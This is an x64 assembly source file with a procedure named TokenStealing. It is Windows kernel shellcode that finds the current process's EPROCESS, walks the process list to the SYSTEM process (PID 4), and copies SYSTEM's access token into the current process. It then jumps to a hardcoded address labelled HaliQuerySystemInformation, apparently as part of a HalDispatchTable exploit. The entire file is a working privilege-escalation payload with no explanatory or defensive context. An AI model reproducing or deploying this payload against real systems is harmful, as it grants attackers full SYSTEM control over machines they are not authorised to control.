_TEXT	SEGMENT

TokenStealing PROC
	get_eproc:
	nop
	nop
	nop
	nop
	nop
	push	rax										;save registers
	push	rcx										;
	push	r9										;
	push	r8										;
	xor     rax, rax								;Get the EPROCESS of current Process
	mov     rax, qword ptr gs:[rax+188h]			;
	mov     rax, qword ptr [rax+0B8h]				;
	mov     r8, rax									;
	parse_eproc:
	mov     rax, qword ptr [rax+1d8h]				;walk the linked process list to find SYSTEM process
	sub     rax, 1d8h								;
	mov     rcx, qword ptr [rax+1d0h]				;
	cmp     rcx, 4									;
	jne     parse_eproc								;
	steal_token:
	mov     r9, qword ptr [rax+248h]				;copy SYSTEM process token to current process
	mov     qword ptr [r8+248h], r9					;
	pop		r8										;restore registers
	pop		r9										;
	pop		rcx										;
	pop		rax										;we are about to overwrite this one but stack allignment is a thing
	mov		rax, qword ptr [2b000000h]				;HaliQuerySystemInformation
	jmp		rax
	ret

TokenStealing ENDP

_TEXT	ENDS

End